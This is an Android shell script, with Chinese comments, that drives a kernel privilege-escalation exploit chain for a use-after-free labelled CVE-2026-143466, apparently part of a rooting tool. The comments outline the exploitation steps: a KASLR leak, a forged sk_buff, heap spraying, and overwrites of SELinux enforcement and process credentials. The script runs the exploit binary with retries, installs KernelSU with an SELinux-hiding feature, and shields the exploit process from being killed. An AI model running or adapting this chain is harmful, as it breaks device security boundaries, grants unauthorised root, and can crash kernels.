#!/system/bin/sh
# ============================================================
# CVE-2026-143466 提权链（IPV6_ADDRFORM 遗留 pinet6 UAF，uid2000 起点）
#
# x143466 单文件完成全部流程：
#   tracefs 泄漏 KASLR slide -> 文件页 pfn -> direct-map 伪造 sk_buff
#   （destructor=sock_rmem_free，KCFI 0x121b693e，fclone=SKB_FCLONE_CLONE）
#   -> IPV6_ADDRFORM 触发集（384）-> 单次中等内存压力 + 10s RCU
#   -> 喷 AF_UNIX dgram（1440 x 48768B）+ dma_heap 64K 块（256）
#   -> 逐个关 stale child：canary pid_max -> Phase A selinux_state.enforcing
#      -> Phase B cred->cap_effective
#   -> ko_patch -> 部署 /data/adb/ksud 与驱动 -> finit_module(allow_shell=1)。
#
# 注意：
#   * 成功后进程永久 pause() 持有全部 fd：绝不能结束它——数百 stale child
#     同时析构会把 pinet6 写到被复用的内存 -> kfree_skb(garbage) -> panic 重启。
#   * 未命中（canary 无命中）安全退出（exit 2），可直接重试：本脚本自动重试，
#     最多 3 轮。
#   * 命中过一半（Phase A/B 之后失败）内核现场已改变，不再重试，需要重启。
#   * 成功后把 x143466 挪进根 cgroup：软重启（stop adbd）的 cgroup.kill 不会
#     波及它（与 143204 的 E151 修复同理，否则被 SIGKILL 关 fd -> 内核崩溃）。
#
# 由 chain.sh 以 shell(uid2000) 身份调用：cve143466-run.sh <manager_pkg>
# ============================================================
set -u
D=/data/local/tmp
KSU=$D/winpad-ksu
CH=$D/winpad-hb/cve143466
X=$CH/x143466
XLOG=$D/x143466.log          # x143466 自己写的日志（路径硬编码在二进制里）
ERR=$D/x143466.err
MARK=$D/cve143466.log        # chain.sh 尾部会 grep 这里的 REBOOT_REQUIRED=1
KERNEL=$(uname -r)
MGR_PKG=${1:-}
MAX_ATTEMPTS=3

say() { echo "[143466] $*"; }
fail() { say "$*"; echo "FLOW_RESULT=FAIL"; exit 1; }

# 命中过一半后内核现场已变（canary 已改 / SELinux 可能停在 Permissive），
# 必须重启再试；也不允许在挂起的 x143466 还在时再跑一轮。
need_reboot() {
  say "$*"
  say "本应用不会自动重启：请手动重启设备后再试（挂起的 x143466 进程请勿强杀）"
  echo "REBOOT_REQUIRED=1" > "$MARK"
  echo "FLOW_RESULT=REBOOT_REQUIRED"
  exit 3
}

# 上一轮挂起的 x143466 仍在（成功后才挂起；若 KernelSU 没加载说明交接失败）：
# 它持有数百 stale child fd，直接重跑等于同时制造第二份，绝不允许。
LEFTOVER=""
for p in /proc/[0-9]*; do
  c=$(cat "$p/comm" 2>/dev/null)
  case "$c" in
    x143466) LEFTOVER="$LEFTOVER x143466(${p#/proc/})" ;;
  esac
done
if [ -n "$LEFTOVER" ]; then
  need_reboot "检测到残留的 143466 提权进程：$LEFTOVER"
fi

[ -x "$X" ] || fail "套件不完整：缺少 x143466"
[ -r "$KSU/ksu-template.ko" ] || fail "套件不完整：缺少 ksu-template.ko"
[ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
[ -x "$KSU/ksud" ] || fail "套件不完整：缺少 ksud"
[ -r "$KSU/syms.txt" ] || fail "套件不完整：缺少 syms.txt"

rm -f "$MARK" "$XLOG" "$ERR" "$D/x143466_kopatch.log" "$D/x143466_su.log" "$D/x466_fake.bin"

say "管理器后端：${MGR_PKG:-unknown}"
say "内核 $KERNEL"
say "安全策略：未命中安全退出可重试（最多 $MAX_ATTEMPTS 轮）；命中后不再重试，成功后挂起进程不可强杀"

ATTEMPT=0
STATE=""
XPID=""
while [ "$ATTEMPT" -lt "$MAX_ATTEMPTS" ]; do
  ATTEMPT=$((ATTEMPT + 1))
  rm -f "$XLOG" "$ERR" "$D/x143466_kopatch.log" "$D/x143466_su.log" "$D/x466_fake.bin"
  say "[$ATTEMPT/$MAX_ATTEMPTS] 运行 x143466 full（约 20-40 秒）"
  setsid "$X" full >/dev/null 2>"$ERR" </dev/null &
  XPID=$!

  STATE=timeout
  j=0
  while [ "$j" -lt 240 ]; do
    if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then STATE=loaded; break; fi
    if grep -q 'DONE mode=full' "$XLOG" 2>/dev/null; then STATE=parked; break; fi
    if ! kill -0 "$XPID" 2>/dev/null; then STATE=exited; break; fi
    sleep 1
    j=$((j + 1))
  done

  if [ "$STATE" = "loaded" ]; then
    # 等 x143466 自己收尾（su 校验 / 释放压力内存 / 伪 skb 指回 pid_max）后挂起
    k=0
    while [ "$k" -lt 30 ]; do
      grep -q 'DONE mode=full' "$XLOG" 2>/dev/null && break
      kill -0 "$XPID" 2>/dev/null || break
      sleep 1
      k=$((k + 1))
    done
    break
  fi

  # 没成功：先把 x143466 的日志转出来，再判断能否重试
  [ -s "$XLOG" ] && sed 's/^/    /' "$XLOG" 2>/dev/null
  [ -s "$ERR" ] && say "stderr：$(tail -c 300 "$ERR" 2>/dev/null | tr '\n' ' ')"

  if [ "$STATE" = "timeout" ]; then
    say "等待超时（240s）：提权进程可能仍在运行，请勿强杀；稍后查看 $XLOG"
    fail "143466 提权超时"
  fi
  if [ "$STATE" = "parked" ]; then
    need_reboot "x143466 已挂起但 KernelSU 未加载（交接失败，日志见上）"
  fi

  # 判断退出原因：优先用 wait 的退出码，拿不到（已被回收）再看日志特征
  RC=""
  wait "$XPID" 2>/dev/null
  RC=$?
  KIND=""
  case "$RC" in
    1) KIND=prefail ;;
    2) KIND=miss ;;
    3|4|5) KIND=half ;;
  esac
  if [ -z "$KIND" ]; then
    if grep -q 'no hit from canary phase' "$XLOG" 2>/dev/null; then KIND=miss
    elif grep -q -e 'phase A no hit' -e 'phase B no hit' -e 'self cred = 0' "$XLOG" 2>/dev/null; then KIND=half
    elif grep -q -e 'PHASE A HIT' -e 'PHASE B HIT' "$XLOG" 2>/dev/null; then KIND=half
    elif [ -s "$XLOG" ]; then KIND=prefail
    fi
  fi

  case "$KIND" in
    miss)
      if [ "$ATTEMPT" -lt "$MAX_ATTEMPTS" ]; then
        say "未命中（canary 无命中，安全退出）：2 秒后重试"
        sleep 2
        continue
      fi
      say "$MAX_ATTEMPTS 轮均未命中（安全退出，无残留）：可再次点击提权重试"
      fail "143466 未命中"
      ;;
    prefail)
      if [ "$ATTEMPT" -lt "$MAX_ATTEMPTS" ]; then
        say "启动阶段失败（尚未触发内核写入）：2 秒后重试"
        sleep 2
        continue
      fi
      fail "$MAX_ATTEMPTS 轮均在启动阶段失败（见上方日志）"
      ;;
    half)
      need_reboot "命中过一半但未完成（exit=$RC；SELinux 可能停在 Permissive / canary 已改）"
      ;;
    *)
      fail "143466 异常退出（exit=$RC），日志见上"
      ;;
  esac
done

say "KernelSU 已加载：$(grep '^kernelsu ' /proc/modules)"
say "x143466 日志："
sed 's/^/    /' "$XLOG" 2>/dev/null

say "收尾：ksud install / 特性开关"
/system/bin/su -c "$KSU/ksud install" >/dev/null 2>&1 || say "ksud install 返回非 0（继续）"
for kv in "su_compat=1" "kernel_umount=1" "selinux_hide=1" "adb_root=0"; do
  k=${kv%%=*}
  v=${kv#*=}
  /system/bin/su -c "/data/adb/ksud feature set $k $v" >/dev/null 2>&1
done

# 挂起的 x143466 挪进根 cgroup：软重启 stop adbd 的 cgroup.kill 不会波及它
# （与 143204 的 E151 修复同理；若被杀，关闭数百 stale child -> 内核崩溃 -> 真重启）
XP=$(pidof x143466 2>/dev/null)
for p in $XP; do
  /system/bin/su -c "echo $p > /sys/fs/cgroup/cgroup.procs" >/dev/null 2>&1
  say "提权进程 x143466($p) cgroup=$(sed -n 's/^0:://p' /proc/$p/cgroup 2>/dev/null)（/ 即根 cgroup，软重启安全）"
done

ENF=$(getenforce 2>/dev/null)
if [ "$ENF" != "Enforcing" ]; then
  /system/bin/su -c "setenforce 1" >/dev/null 2>&1
fi
say "SELinux=$(getenforce 2>/dev/null)"
if /system/bin/su -c 'id' 2>/dev/null | grep -q 'uid=0'; then
  say "su 验证通过：$(/system/bin/su -c 'id' 2>/dev/null)"
else
  say "提示：模块已加载，但当前 shell 调用 su 未通过，请在管理器中确认"
fi
say "提权进程 x143466 正挂起持有 fd：请勿强杀；临时 Root 重启后失效；禁止执行 ksud unload"
echo "FLOW_RESULT=OK"
exit 0
